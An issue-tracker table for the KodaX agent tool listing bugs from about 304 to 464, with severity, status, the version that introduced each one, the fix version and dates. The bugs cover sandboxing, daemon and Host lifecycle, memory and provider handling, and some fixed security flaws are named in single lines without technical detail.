| 464 | High | Resolved | The SDK type build fails on `KodaX-next-dev` | `3c00658c4` (Host library) | unreleased (`KodaX-next-dev`) | 2026-12-03 | 2026-12-03 |
| 463 | Medium | Resolved | Undo of an approved change outside the workspace is refused | `e957d1c2c` (approved outside writes) | `v0.7.97-rc.10` | 2026-12-03 | 2026-12-03 |
| 462 | Medium | Resolved | Under the default note memory, the legacy memory curator still runs | `b8e16314f` (note memory) | unreleased (`KodaX-next-dev`) | 2026-12-03 | 2026-12-03 |
| 461 | Medium | Resolved | Note reflection after a Run on a lent credential fails and is billed to the ended Run | `c8d76236f` (background note reflection) | unreleased (`KodaX-next-dev`) | 2026-12-03 | 2026-12-03 |
| 460 | High | Resolved | `kodax -p` can print an empty or cut reply when the Host deletes the temporary Session first | `570081697` (one-shot over v2) | unreleased (`KodaX-next-dev`) | 2026-12-03 | 2026-12-03 |
| 459 | High | Resolved | A Session without the memory tools still gets the Host owner's memory, and A2A Runs read the owner's notes | `b8e16314f` (note memory) | unreleased (`KodaX-next-dev`) | 2026-12-03 | 2026-12-03 |
| 458 | High | Resolved | An app that excludes `spawn_agent` is told "Delegation is unavailable" and stops using its own delegation tools | `9055a4c17` (Worker guidance trimmed by capability) | `v0.7.97-rc.10` | 2026-12-02 | 2026-12-02 |
| 457 | High | Resolved | Host-owned A2A serving holds KodaX at "Initializing Agent connections" until startup times out | FEATURE_298 T21 (A2A serving inside the Host) | `v0.7.97-rc.7` | 2026-11-30 | 2026-11-30 |
| 456 | High | Resolved | The Windows sandbox launch probe fails in the Host's cwd, so a ready sandbox reports setup required and every retry asks for UAC | explicit execution doctor (`doctorSandboxExecution`) | `v0.7.97-rc.7` | 2026-11-30 | 2026-11-30 |
| 455 | Low | Open | Side chat gaps left after FEATURE_307 | FEATURE_307 (unreleased, `KodaX-next-dev`) | — | 2026-11-24 | — |
| 454 | Medium | Resolved | Inline base64 images in Script tool calls are stored in the session file several times | Script cell records | `v0.7.97` (landed after `v0.7.97-rc.5`) | 2026-11-28 | 2026-11-28 |
| 453 | High | Resolved | One oversized `run.await` result makes the client reconnect forever, and every session stays at "preparing" | Run results copying all Session extension records | `v0.7.97` (landed after `v0.7.97-rc.5`) | 2026-11-28 | 2026-11-28 |
| 452 | Medium | Resolved | Image token estimates are a flat 1500, and the auto-compaction notice shows only the size before | flat image estimate | `v0.7.97` (landed after `v0.7.97-rc.5`) | 2026-11-28 | 2026-11-28 |
| 451 | High | Resolved | The AMA work-budget dialog counts tool calls, appears near turn 50, and "Stop" does not stop | managed work budget | `v0.7.97` (landed after `v0.7.97-rc.5`) | 2026-11-28 | 2026-11-28 |
| 450 | High | Resolved | A session whose history the provider keeps rejecting is never offered recovery | session recovery offer | `v0.7.97` (landed after `v0.7.97-rc.4`) | 2026-11-28 | 2026-11-28 |
| 449 | High | Resolved | An image over the provider's pixel limit blocks every later request in the session | image `read` / history replay; recovery since Issue 335 | `v0.7.97` (landed after `v0.7.97-rc.4`) | 2026-11-28 | 2026-11-28 |
| 448 | High | Resolved | Windows sandbox setup fails when UAC is approved late, and its failures have no codes | Windows v2 sandbox setup | `v0.7.97` (landed after `v0.7.97-rc.3`) | 2026-11-27 | 2026-11-27 |
| 447 | Medium | Resolved | One badly formed Memory key throws away the whole episode review | `v0.7.85` | `v0.7.97` | 2026-11-26 | 2026-12-07 |
| 446 | High | Resolved | Automatic Memory writes are rejected when the reviewer cites evidence as a target | `v0.7.85` | `v0.7.97` | 2026-11-26 | 2026-12-07 |
| 445 | Medium | Resolved | A Run with no reasoning setting fails on a model that always thinks | `v0.7.57` | `v0.7.97` | 2026-11-26 | 2026-12-07 |
| 444 | High | Resolved | A multi-line edit on a CRLF file joins the next line onto the replacement | `v0.7.15` | `v0.7.97` | 2026-11-26 | 2026-12-07 |
| 443 | High | Resolved | Windows Defender quarantines the sandbox helper that PowerShell writes into AppData | native artifact store V3 (PowerShell provisioning) | `v0.7.97` (landed after `v0.7.97-rc.2`) | 2026-11-25 | 2026-11-25 |
| 442 | Medium | Resolved | Gemini and pi-messages replay another model's tool calls as text | `v0.7.97-alpha.12` | `v0.7.97` (landed after `v0.7.97-rc.1`) | 2026-11-23 | 2026-11-23 |
| 441 | High | Resolved | Replayed reasoning from another model becomes reply text, and models learn to write their thinking into the answer | `v0.7.97-alpha.12` | `v0.7.97` (landed after `v0.7.97-rc.1`) | 2026-11-23 | 2026-11-23 |
| 437 | Low | Open | Per-session write-lock directories are never reclaimed (`memory-review-inbox` removed in FEATURE_309) | pre-`v0.7.85` | - | 2026-11-22 | - |
| 436 | Medium | Resolved | Test runs left about 3600 review entries in the real config home | before `v0.7.97` | `fee13b700` (test setup) | 2026-11-22 | 2026-11-22 |
| 435 | Medium | Resolved | The memory review inbox scan locks every session ever run, and nothing reclaims its directories | `v0.7.85` | `v0.7.97` (landed after `v0.7.97-beta.13`) | 2026-11-22 | 2026-11-22 |
| 434 | High | Resolved | Windows process snapshots block the Host event loop for about a second per bash call | `v0.7.69` | `v0.7.97` (landed after `v0.7.97-beta.13`) | 2026-11-22 | 2026-11-22 |
| 433 | High | Resolved | An extension's internal tool calls stay running in the Session view | every version with extension `invokeTool` / `executeProcess` | `v0.7.97` (landed after `v0.7.97-beta.13`) | 2026-11-22 | 2026-11-22 |
| 432 | Medium | Resolved | LLM retry classification misses transient errors and misreads permanent ones | every version with `KodaXBaseProvider.isRateLimitError` | `v0.7.97` (landed after `v0.7.97-beta.13`) | 2026-11-22 | 2026-11-22 |
| 431 | Medium | Resolved | Preferred strict tools send untyped schema nodes and repeat the same rejection | every version with `strict: 'prefer'` tool constraints | `v0.7.97` (landed after `v0.7.97-beta.13`) | 2026-11-22 | 2026-11-22 |
| 430 | High | Resolved | The daemon preflight reads every Session and fails on one busy write | every version with the daemon preflight | `v0.7.97` (landed after `v0.7.97-beta.12`) | 2026-11-21 | 2026-11-21 |
| 429 | Medium | Resolved | A status check pays for the full daemon preflight and oversized reads | every version with `daemon.management.get` | `v0.7.97` (landed after `v0.7.97-beta.12`) | 2026-11-21 | 2026-11-21 |
| 428 | High | Resolved | The daemon reports a recovering Session as an internal error | daemon wire since Actor settlement fences | `v0.7.97` (landed after `v0.7.97-beta.12`) | 2026-11-21 | 2026-11-21 |
| 427 | Medium | Resolved | Retired Run inputs are ignored without telling the caller | `v0.7.97-beta.12` | `v0.7.97` (landed after `v0.7.97-beta.12`) | 2026-11-21 | 2026-11-21 |
| 426 | High | Resolved | The managed Worker saves the prepared prompt instead of the user's words | `v0.7.97-beta.12` | `v0.7.97` (landed after `v0.7.97-beta.12`) | 2026-11-21 | 2026-11-21 |
| 425 | Medium | Resolved | The same malformed-record warning fills daemon.log | every version | `v0.7.97` (landed after `v0.7.97-beta.12`) | 2026-11-21 | 2026-11-21 |
| 424 | High | Resolved | A failed client cleanup blocks every later start after the Host has exited | `v0.7.97-alpha.2` | `v0.7.97` (landed after `v0.7.97-beta.12`) | 2026-11-21 | 2026-11-21 |
| 423 | High | Resolved | A2A callers read and write the Host owner's memory | `v0.7.69` | `v0.7.97` (landed after `v0.7.97-beta.11`) | 2026-11-20 | 2026-11-20 |
| 422 | Medium | Resolved | A directory alias lets text tools rewrite the trusted project Exec Policy | `v0.7.96-alpha.5` | `v0.7.97` (landed after `v0.7.97-beta.11`) | 2026-11-20 | 2026-11-20 |
| 421 | High | Resolved | A Stop can wait five minutes and end as a network failure | v0.7.97-alpha.12 | `v0.7.97` (landed after `v0.7.97-beta.11`) | 2026-11-20 | 2026-11-20 |
| 420 | High | ready | A repository can pre-approve shell commands through its project config | `v0.4.6` | - | 2026-11-19 | - |
| 419 | High | Resolved | Opening a repository runs its constructed tool code without approval | `v0.7.28` | `v0.7.97` (landed after `v0.7.97-beta.11`) | 2026-11-19 | 2026-11-19 |
| 418 | High | Resolved | A2A Tasks in one context lose the earlier conversation | `v0.7.85` (FEATURE_291) | `v0.7.97` (landed after `v0.7.97-beta.11`) | 2026-11-18 | 2026-11-18 |
| 417 | High | Resolved | Host `create` and `fork` accept session ids that leave the sessions directory | observed on `v0.7.97-beta.11`; first affected version unknown | `v0.7.97` (landed after `v0.7.97-beta.11`) | 2026-11-17 | 2026-11-17 |
| 416 | High | Resolved | Provider requests carry no session id for gateways | every released version | `v0.7.97` (landed after `v0.7.97-beta.11`) | 2026-11-17 | 2026-11-17 |
| 415 | High | Resolved | Ordinary requests start with a Skill search, and weak models load unrelated Skills | `v0.7.97-beta.5` (compact Worker projection) | `v0.7.97` (landed after `v0.7.97-beta.11`) | 2026-11-17 | 2026-11-18 |
| 414 | Low | Open | Remaining Stop-chain limits after the v3 settlement fence | `v0.7.84` | - | 2026-11-17 | - |
| 413 | Medium | Resolved | Stop-chain paths that still wait for a restart or retry without end | `v0.7.84`-`v0.7.85` | `v0.7.97` (landed after `v0.7.97-beta.11`) | 2026-11-17 | 2026-11-17 |
| 412 | High | Resolved | Stop never finishes after a sibling interruption save commits late | `v0.7.84` | `v0.7.97` (landed after `v0.7.97-beta.11`) | 2026-11-17 | 2026-11-17 |
| 411 | Medium | Resolved | Space's memory UI cannot see notes while note memory is on by default | FEATURE_308 default flip (unreleased, `KodaX-next-dev`) | Paired FEATURE_309 development builds (unreleased) | 2026-11-15 | 2026-12-10 |
| 410 | Medium | Resolved | A client exit stop with a connected peer drains the Host and answers late | `v0.7.97-alpha.2` (client exit receipts) | `v0.7.97-beta.9` | 2026-11-13 | 2026-11-13 |
| 409 | High | Resolved | Windows daemon Job proof and failed-start cleanup prevent recovery | observed in v0.7.97-beta.4 (customer report); PowerShell Job probe since v0.7.97-alpha.7 | `v0.7.97-beta.8` | 2026-11-12 | 2026-11-12 |
| 408 | Medium | Resolved | Space SDK leaks user image labels, rejects non-PNG attachments and loses extension approval attribution | observed in v0.7.97-beta.6; visual input/tools since beta.5 | `v0.7.97-beta.7` | 2026-11-12 | 2026-11-12 |
| 407 | Medium | Resolved | Passive connections and exit receipts ignore the session storage owner | v0.7.97-alpha.7 (storage-owner redirect) | `v0.7.97-beta.6` (FEATURE_305 T3+T4) | 2026-11-10 | 2026-11-11 |
| 406 | High | Resolved | A CLI redirected to Space's Host fails `daemon start` verification and provider credential authorization | `daemon start` check v0.7.97-alpha.1, exposed by the v0.7.97-alpha.7 redirect; credential profile fence v0.7.97-alpha.12 | `v0.7.97-beta.6` | 2026-11-10 | 2026-11-10 |
| 405 | High | Resolved | Space and the CLI refuse to share a compatible Host from another installation or version | v0.7.97-alpha.1 (Host build refresh); busy older-Host refusal since v0.7.79 | `v0.7.97-beta.6` | 2026-11-10 | 2026-11-10 |
| 404 | High | Resolved | Linux kernels before 5.8 reject every trusted text write | v0.7.96 (FEATURE_295) | `v0.7.97-beta.6` | 2026-11-10 | 2026-11-10 |
| 403 | High | Resolved | Linux native text authority cannot load on glibc 2.17 hosts | v0.7.96 (FEATURE_295); 2.28 floor since Issue 328 | `v0.7.97-beta.6` | 2026-11-10 | 2026-11-10 |
| 402 | High | Resolved | A failed native text addon load crashes the next tracked write | v0.7.96 (FEATURE_295) | `v0.7.97-beta.6` | 2026-11-10 | 2026-11-10 |
| 401 | Low | Resolved | Memory review inbox keeps every finished job's files and test-made jobs | unknown; observed at v0.7.97-beta.4 | FEATURE_309 development build (unreleased) | 2026-11-10 | 2026-12-10 |
| 400 | Medium | Resolved | Agent home keeps retired runtime state forever and `daemon.log` grows without bound | retired writers in v0.7.96 and v0.7.97-alpha.1/alpha.12; observed at v0.7.97-beta.4 | `v0.7.97-beta.5` | 2026-11-10 | 2026-11-10 |
| 399 | High | Resolved | A replaced profile file silently moves every Windows sandbox command to the host | setup-owned profile roots since v0.7.96 (`ea4d796ee`); observed at v0.7.97-beta.4 | `v0.7.97-beta.5` | 2026-11-10 | 2026-11-10 |
| 398 | Medium | Resolved | Cold shared Host start rereads every unresolvable Run child record | Run-record retention since v0.7.97-alpha.12; slow cold starts observed from 2026-10-31 | `v0.7.97-beta.5` | 2026-11-10 | 2026-11-10 |
| 397 | Low | Resolved | Builtin skill-creator activation lists 14 `.d.ts` typing files | v0.7.97-beta.4 (c50d24c27) | `v0.7.97-beta.5` | 2026-11-09 | 2026-11-09 |
| 396 | Medium | Resolved | Skill edits in a running REPL session need `/reload` to take effect | unknown; present at v0.7.97-beta.4 | `v0.7.97-beta.5` | 2026-11-09 | 2026-11-09 |
| 395 | Medium | needs-info | Intermittent oversized-output Runtime test failure has no captured cause | unknown; observed at e37aef47a (v0.7.97-beta.4) | — | 2026-11-09 | — |
| 394 | Medium | Open | Agent and Script whole-task non-inferiority is unproven | work modes in v0.7.97 | — | 2026-11-09 | — |
| 393 | Low | Resolved | `worktree remove` reports a branch deleted when `branch -D` failed | unknown; present at 08ce2f742 | `v0.8.0-alpha.1` | 2026-11-09 | 2026-12-16 |
| 392 | Low | Resolved | `cyclic_dependencies` prints a strongly connected component as a fake chain | unknown; present at 08ce2f742 | `v0.8.0-alpha.1` | 2026-11-09 | 2026-12-16 |
| 391 | Low | Resolved | `code_search` skips `.mts` and `.cts` files | unknown; present at 08ce2f742 | `v0.8.0-alpha.1` | 2026-11-09 | 2026-12-16 |
| 390 | Low | Open | Skill-discovery natural eval cannot run without a Git-free temp root | eval harness limitation found 2026-10-28 | — | 2026-11-09 | — |
| 389 | Low | Resolved | Lone UTF-16 surrogates in tool text make GLM Coding return HTTP 500 | observed 2026-09-14; first affected version unknown | `v0.8.0-alpha.1` | 2026-11-09 | 2026-12-16 |
| 388 | Medium | Resolved | SDK history capacity fixture observes the parent before the worker on Windows | observed in v0.7.97-beta.3 Release CI; first affected version unknown | `v0.7.97-beta.5` | 2026-11-08 | 2026-11-08 |
| 387 | Medium | Resolved | Busy-Session Ink attach fixture times out before the prompt renders on Windows | observed in v0.7.97-beta.4 Release CI; first affected version unknown | `v0.7.97-beta.5` | 2026-11-08 | 2026-11-08 |
| 386 | High | Resolved | Extension `exec` can take over 30 seconds on Windows | observed in v0.7.97-beta.4 Release CI; first affected version unknown | `v0.7.97-beta.5` | 2026-11-08 | 2026-11-08 |
| 385 | Low | Resolved | Inline Runtime agent home is outside model write protection | inline `homeDir` Runtimes; visible with Issue 380 | `v0.7.97-beta.5` | 2026-11-05 | 2026-11-05 |
| 384 | Low | Resolved | Nested workflows and CLI print-mode commands ignore KODAX_HOME | FEATURE_246 Part E; CLI commands earlier | `v0.7.97-beta.5` | 2026-11-04 | 2026-11-04 |
| 383 | Low | Open | Volcengine instance metadata address is not confirmed | Issue 381 metadata set | — | 2026-11-04 | — |
| 382 | Low | Resolved | User Skill discovery ignores KODAX_HOME | FEATURE_194 v0.7.43 or earlier | `v0.7.97-beta.5` | 2026-11-04 | 2026-11-04 |
| 381 | High | Resolved | `web_fetch` can read cloud metadata and follow public redirects into the private network | first affected version unknown | `v0.7.97-beta.5` | 2026-11-04 | 2026-11-04 |
| 380 | High | Resolved | Model writes can install Host-loaded extensions and integrations | first affected version unknown | `v0.7.97-beta.5` | 2026-11-04 | 2026-11-04 |
| 379 | High | Resolved | Extension `tool:before` fails open on a throw or hang | first affected version unknown | `v0.7.97-beta.5` | 2026-11-04 | 2026-11-04 |
| 378 | High | Resolved | Extension tool policy is skipped or doubled on some dispatch paths | first affected version unknown | `v0.7.97-beta.5` | 2026-11-04 | 2026-11-04 |
| 377 | Medium | Resolved | Child Agents expose failing Goal tools and bypass the root goal budget | FEATURE_192 v0.7.44; first affected version unknown | `v0.7.97-beta.5` | 2026-10-31 | 2026-10-31 |
| 375 | High | Resolved | Constrained Skill shell patterns admit extra effects | observed on aeb16fef; first affected version unknown | `v0.7.97-alpha.11` | 2026-10-29 | 2026-10-29 |
| 374 | Medium | Resolved | Client question adapters lose unanswered semantics | observed on aeb16fef; first affected version unknown | `v0.7.97-alpha.11` | 2026-10-29 | 2026-10-29 |
| 373 | Low | Resolved | Streaming progress mixes character and token units | observed in v0.7.97-alpha.10; first affected version unknown | `v0.7.97-alpha.11` | 2026-10-29 | 2026-10-29 |
| 372 | Medium | Resolved | Windows setup readiness misses filesystem capability failures seen by a console Host | observed in v0.7.97-alpha.10; first affected version unknown | `v0.7.97-alpha.11` | 2026-10-29 | 2026-10-29 |
| 371 | Medium | Open | Intermittent slow shared Host startup and first Session read | observed in v0.7.97-alpha.10; first affected version unknown | startup recovery only: `v0.7.97-alpha.11` | 2026-10-28 | — |
| 370 | Medium | Resolved | Long history wheel navigation cannot return after a saved revision changes | observed in v0.7.97-alpha.10; first affected version unknown | `v0.7.97-alpha.11` | 2026-10-28 | 2026-10-28 |
| 369 | High | Resolved | Concurrent resume launchers fail while refreshing an older Host | observed in v0.7.97-alpha.5; first affected version unknown | `v0.7.97-alpha.6` | 2026-10-15 | 2026-10-15 |
| 368 | Medium | Resolved | Unsubmitted REPL Sessions leave empty persisted history | v0.7.97-alpha.1; Host migration commits 3301a452 / 0914f589 | `v0.7.97-alpha.6` | 2026-10-14 | 2026-10-14 |
| 367 | Medium | Resolved | Daemon preflight repeatedly scans during an in-flight mutation | observed in v0.7.97-alpha.4; first affected version unknown | `v0.7.97-alpha.5` | 2026-10-13 | 2026-10-13 |
| 366 | Medium | Resolved | Host test readiness races cold Actor preparation | observed during v0.7.97-alpha.3 validation; first affected version unknown | post-v0.7.97-alpha.3 working tree (unreleased) | 2026-10-10 | 2026-10-10 |
| 365 | High | Resolved | Provider fallback drops child usage and bypasses Workflow budgets | output-component regression in v0.7.97-alpha.3; earlier total loss | post-v0.7.97-alpha.3 working tree (unreleased) | 2026-10-10 | 2026-10-10 |
| 364 | Medium | Resolved | MCP stdio reports failed writes as successful sends | observed in v0.7.97-alpha.3; first affected version unknown | post-v0.7.97-alpha.3 working tree (unreleased) | 2026-10-10 | 2026-10-10 |
| 363 | High | Resolved | Mouse copy-on-select crashes on a closed clipboard helper pipe | reported in v0.7.97-alpha.2; first affected version unknown | post-v0.7.97-alpha.3 working tree (unreleased) | 2026-10-10 | 2026-10-10 |
| 362 | Medium | Resolved | Duplicate terminal-review claims prevent scoped startup recovery | observed during v0.7.97-alpha.1 validation; first affected version unknown | post-v0.7.97-alpha.3 working tree (unreleased) | 2026-10-09 | 2026-10-11 |
| 361 | Medium | Resolved | ACP's next prompt can fail during a transient Session read boundary | observed during v0.7.97-alpha.1 validation; first affected version unknown | v0.7.97-alpha.1 worktree (unreleased) | 2026-10-08 | 2026-10-09 |
| 360 | Medium | Resolved | Resume catalog fixture spends its deadline on unrelated repository analysis | v0.7.97-alpha.1 product catalog integration fixture | v0.7.97-alpha.1 worktree (unreleased) | 2026-10-08 | 2026-10-08 |
| 359 | High | Resolved | Linux argv ownership checks reject SDK Hosts and reclaim live fences | `e43d6da6`, v0.7.97-alpha.1 release validation | v0.7.97-alpha.1 worktree (unreleased) | 2026-10-08 | 2026-10-08 |
| 358 | Medium | Resolved | Long-line history layout exceeds the Linux Node 20 CI guard | observed at `af6d7a7d` during v0.7.97-alpha.1 validation; first affected version unknown | v0.7.97-alpha.1 worktree (unreleased) | 2026-10-08 | 2026-10-08 |
| 357 | Medium | Resolved | Output ownership fixture counts learning reviews as answers | observed during v0.7.97-alpha.1 release validation | v0.7.97-alpha.1 worktree (unreleased) | 2026-10-08 | 2026-10-08 |
| 356 | Medium | Resolved | Interactive Ink fixtures inherit CI static-output mode | observed during v0.7.97-alpha.1 release validation | v0.7.97-alpha.1 worktree (unreleased) | 2026-10-08 | 2026-10-08 |
| 355 | High | Resolved | A SIGKILLed daemon's zombie pid wedges crash recovery on Linux | observed during v0.7.97-alpha.1 release validation | v0.7.97-alpha.1 worktree (unreleased) | 2026-10-08 | 2026-10-08 |
| 354 | High | Resolved | Frontmatter hooks never execute on Linux where /bin/sh is dash | observed during v0.7.97-alpha.1 release validation | v0.7.97-alpha.1 worktree (unreleased) | 2026-10-08 | 2026-10-08 |
| 353 | Medium | Open | Workflow control applied to a terminal run freezes the process projection at the requested state | observed during v0.7.97-alpha.1 release validation | — | 2026-10-08 | — |
| 352 | Medium | Resolved | Model commands and local command feedback disappear after Host view replacement | confirmed at `394d4134`; first affected version unknown | v0.7.96-rc.11 worktree (unreleased) | 2026-09-27 | 2026-09-27 |
| 351 | High | Resolved | Historical client notices displace the following Run output from the viewport tail | confirmed at `d552be47`; first affected version unknown | v0.7.96-rc.11 worktree (unreleased) | 2026-09-24 | 2026-09-24 |
| 350 | Medium | Resolved | Normal REPL loses browsable history when a bounded Host view replaces it | Product Client display replacement; confirmed against `c447c0f3` | v0.7.96-rc.11 worktree (unreleased) | 2026-09-24 | 2026-09-26 |
| 349 | High | Resolved | Quoted managed protocol markers truncate ordinary assistant answers | confirmed at `d552be47`; first affected version unknown | v0.7.96-rc.11 worktree (unreleased) | 2026-09-24 | 2026-09-24 |
| 348 | High | Resolved | Partial conversation pages place the final answer before older tools | confirmed at `d552be47`; first affected version unknown | v0.7.96-rc.11 worktree (unreleased) | 2026-09-24 | 2026-09-24 |
| 347 | Medium | Resolved | Off-window item reads truncate high-block canonical messages | confirmed at `394d4134` | v0.7.96-rc.11 worktree (unreleased) | 2026-09-27 | 2026-09-27 |
| 346 | Medium | Resolved | Stalled ordinary-history reads keep wheel navigation waiting indefinitely | confirmed at `394d4134` | v0.7.96-rc.11 worktree (unreleased) | 2026-09-27 | 2026-09-27 |
| 345 | Medium | Resolved | Wheel down cannot leave a short frozen ordinary-history window | confirmed at `394d4134` | v0.7.96-rc.11 worktree (unreleased) | 2026-09-27 | 2026-09-27 |
| 344 | Medium | Open | Interrupted-Run eval lacks per-request timeout, total usage budget, and incremental raw preservation | unreleased (`c232d7b5`); confirmed at `efe33d7d` | — | 2026-10-01 | — |
| 343 | Medium | Resolved | Windows sandbox unit fixtures provision mock-SID artifacts and remove files in the live native cache | observed with v0.7.96-rc.13; first affected release unknown | working tree (unreleased) | 2026-10-01 | 2026-10-01 |
| 342 | High | Open | Windows interactive REPL exits during final output without a terminal Run event | observed with v0.7.96-rc.13; first affected release unknown | — | 2026-10-01 | — |
| 341 | High | Resolved | Windows startup skips NUL-device ACL repair after reboot because the durable setup marker remains current | v0.7.96-alpha.6 (`0aff6f91`) | `v0.7.96-rc.14` | 2026-10-01 | 2026-10-01 |
| 340 | High | Resolved | Interrupted Run progress missing from next turn; compacted history ambiguous after internal context split a tool pair | observed with v0.7.96-rc.13; first affected release unknown | `v0.7.96-rc.14` | 2026-09-29 | 2026-09-29 |
| 339 | Medium | Resolved | Background Git probes repeatedly trigger macOS developer-tools installation prompts | observed with v0.7.96-rc.10; first affected release unknown | `v0.7.96-rc.11` | 2026-09-23 | 2026-09-23 |
| 338 | High | Resolved | Windows daemon state replacement fails under concurrent JSON readers | confirmed at `0ec6aa41`; first affected release not established | `v0.7.96-rc.9` | 2026-09-21 | 2026-09-21 |
| 337 | High | Resolved | Windows startup candidate survives launcher death; safe handoff must preserve concurrent clients | confirmed v0.7.96-rc.8; first affected release unknown | v0.7.96-rc.8 working tree (unreleased) | 2026-09-20 | 2026-09-20 |
| 336 | High | Resolved | REPL acceptance probes leave temporary shared daemons running after teardown | a72f test fixtures, observed 2026-09-17/19 | v0.7.96-rc.8 working tree (unreleased) | 2026-09-20 | 2026-09-20 |
| 335 | High | Resolved | Invalid existing image files poison GLM Coding tool-history replay; nested upstream error codes are lost | confirmed v0.7.96-rc.4; image path predates b25c5142 | `v0.7.96-rc.5` | 2026-09-14 | 2026-09-14 |
| 334 | High | Resolved | New Session journal initialization scans unrelated Run logs; stale cached floors break lost-cursor recovery | confirmed v0.7.96-rc.3; first affected release not established | `v0.7.96-rc.4` | 2026-09-13 | 2026-09-13 |
| 333 | High | Resolved | Windows sandbox ACL grants break host OpenSSH | confirmed v0.7.96-beta.4; first affected release not established | v0.7.96-beta.5 | 2026-09-10 | 2026-09-10 |
| 332 | High | Resolved | Bundled compaction reads a duplicate Provider credential scope and never acquires scoped keys | scoped lease bundle path (confirmed v0.7.96-beta.1) | v0.7.96-beta.2 | 2026-09-07 | 2026-09-07 |
| 331 | High | Resolved | Scoped custom Provider credential verification ignores active credential authority | run-scoped credential verification path (confirmed v0.7.95) | v0.7.96-beta.2 | 2026-09-04 | 2026-09-04 |
| 330 | High | Resolved | Child Agent provider failures after tool execution collapse to `failed without output` | v0.7.95 and earlier | v0.7.96-beta.2 | 2026-09-04 | 2026-09-04 |
| 329 | High | Resolved | Provider adapters serialize empty tool arrays for tool-free requests | v0.7.95 and earlier | v0.7.96-beta.2 | 2026-09-04 | 2026-09-04 |
| 328 | High | Resolved | Linux FEATURE_295 native text authority requires glibc newer than the supported private-deployment floor | v0.7.96-alpha.1 Linux native release build | v0.7.96-beta.1 | 2026-09-03 | 2026-09-03 |
| 327 | High | Resolved | Windows Bun release loses terminal input after selecting a session with bare `kodax -r` | Bun-compiled Windows release archive (confirmed v0.7.96-alpha.5) | v0.7.96-alpha.6 | 2026-09-01 | 2026-09-01 |
| 326 | High | Resolved | Machine-global ACL admission and filesystem-effect coordination serialized independent sandbox Bash and trusted writes across KodaX processes | initial v0.7.96-alpha.4 source candidate (`fbbe3ca8`) | v0.7.96-alpha.6 | 2026-08-30 | 2026-09-01 |
| 325 | High | Resolved | Windows exit settlement crashes with `windowsAclPowerShellExecutable is not defined` after the FEATURE_295 helper cleanup left the boot-identity probe calling a deleted function | FEATURE_295 Windows boot identity probe | v0.7.96-alpha.2 | 2026-08-28 | 2026-08-28 |
| 324 | Medium | Resolved | Repeated same-file edits with identical line stats still collapse, dropping every diff but the last | FEATURE_067 tool summary collapse | `v0.8.0` (`FEATURE_324` TUI v2) | 2026-08-28 | 2026-12-16 |
| 323 | Medium | Resolved | Quota-worded non-429 provider errors retry as rate limits but report as upstream errors | v0.7.96 status-bucketed runtime failure taxonomy | `v0.8.0-alpha.1` | 2026-08-28 | 2026-12-16 |
| 322 | Medium | Resolved | Irreducible-input compaction resets the summarizer circuit-breaker counter to zero, disarming protection for later ordinary turns | FEATURE_296 breaker-bounded hard-pressure compaction | post-v0.7.97-alpha.9 local fix (unreleased) | 2026-08-28 | 2026-10-21 |
| 321 | Medium | Resolved | Every runtime cancellation terminal attributes the stop to the user, including runtime shutdown and internal aborts | v0.7.96 runtime failure-detail cancellation receipt | `v0.8.0-alpha.1` | 2026-08-28 | 2026-12-16 |
| 320 | High | Resolved | Unix trusted text commit reads the target before locking and can misclassify a concurrent replace as a hard link | FEATURE_295 Unix trusted text transaction | v0.7.96-alpha.1 | 2026-08-28 | 2026-08-28 |
| 319 | High | Resolved | Electron ASAR virtual stats fail native artifact identity verification despite physical unpacked bytes | FEATURE_295 packaged Electron native verification | v0.7.96-alpha.1 | 2026-08-28 | 2026-08-28 |
| 318 | High | Resolved | Native shell admission writes traversal ACEs to every allow-root ancestor and can hang while Windows propagates a profile DACL | FEATURE_295 first native capability plan | v0.7.96-alpha.1 | 2026-08-27 | 2026-08-27 |
| 317 | High | Resolved | A hash-correct package hardlink is rejected before ASRT runner import and silently sends Windows Bash to normal permissions | FEATURE_295 protected ASRT artifact import | v0.7.96-alpha.1 | 2026-08-27 | 2026-08-27 |
| 316 | High | Resolved | A concurrent Windows reader can win the final replace race and make trusted Write return Win32 error 5 | FEATURE_295 Windows atomic text replace | v0.7.96-alpha.1 | 2026-08-27 | 2026-08-27 |
| 315 | Medium | Resolved | Native artifact staging exceeds legacy Windows path limits although the final cache path is valid | FEATURE_295 PowerShell 5.1 artifact staging | v0.7.96-alpha.1 | 2026-08-27 | 2026-08-27 |
| 314 | High | Resolved | Per-command propagation of fixed sensitive-root denies serializes independent Windows shells | FEATURE_295 first native-shell draft | v0.7.96-alpha.1 | 2026-08-27 | 2026-08-27 |
| 313 | High | Resolved | Stale inherited shared-account ACEs make every fresh Windows shell fail admission after reboot or setup | pre-FEATURE_295 shared-account ACL grants | v0.7.96-alpha.1 | 2026-08-27 | 2026-08-27 |
| 312 | High | Resolved | A dead Windows shell request makes native control-state repair permanently reject the non-empty directory | FEATURE_295 protected native shell control state | v0.7.96-alpha.1 | 2026-08-27 | 2026-08-27 |
| 311 | High | Resolved | Windows Session event cursor replacement fails under a non-delete-sharing handle and workspace shell authority includes Runtime state | Runtime per-Session sequence cursor / workspace shell root grant | v0.7.96-alpha.1 | 2026-08-27 | 2026-08-27 |
| 310 | High | Resolved | Trusted Write cannot replace a Windows file owned by an old or current sandbox identity | FEATURE_295 Windows metadata preservation | v0.7.96-alpha.1 | 2026-08-27 | 2026-08-27 |
| 309 | Medium | Open | An explicit ambient compatibility ACE can bypass a later Windows root capability | Windows v2 Codex-compatible restricted token | - | 2026-08-27 | - |
| 308 | Medium | Open | ASRT's fixed Windows proxy range caps simultaneous distinct network-policy brokers | ASRT 0.0.65 Windows network proxy | - | 2026-08-27 | - |
| 307 | High | Open | ASRT launches the shared-account Windows shell runner before KodaX can attach a creation-time process DACL or Job | Windows v2 ASRT runner bootstrap | - | 2026-08-26 | - |
| 306 | High | Resolved | ASRT Windows consumes runner stdin as control data, so sandboxed text helpers inherit EOF and every real write fails | Windows ASRT process backend through 0.0.73 | v0.7.96-alpha.1 | 2026-08-25 | 2026-08-26 |
| 305 | Medium | Resolved | A cross-Runtime idle close queues an account-wide cleanup transition that blocks same-policy writes in the queueing Runtime until the other Runtime's command completes | v0.7.9x durable cleanup-transition serialization (pre-existing; surfaced by the Issue-304 cross-review) | v0.7.96-alpha.1 | 2026-08-25 | 2026-08-26 |
| 304 | High | Resolved | A long-lived background sandbox command parks a workspace session reset and every later text mutation fails closed as unavailable | v0.7.9x Windows pending-reset fail-closed (sandboxRuntime:5) | v0.7.96-alpha.1 | 2026-08-24 | 2026-08-25 |
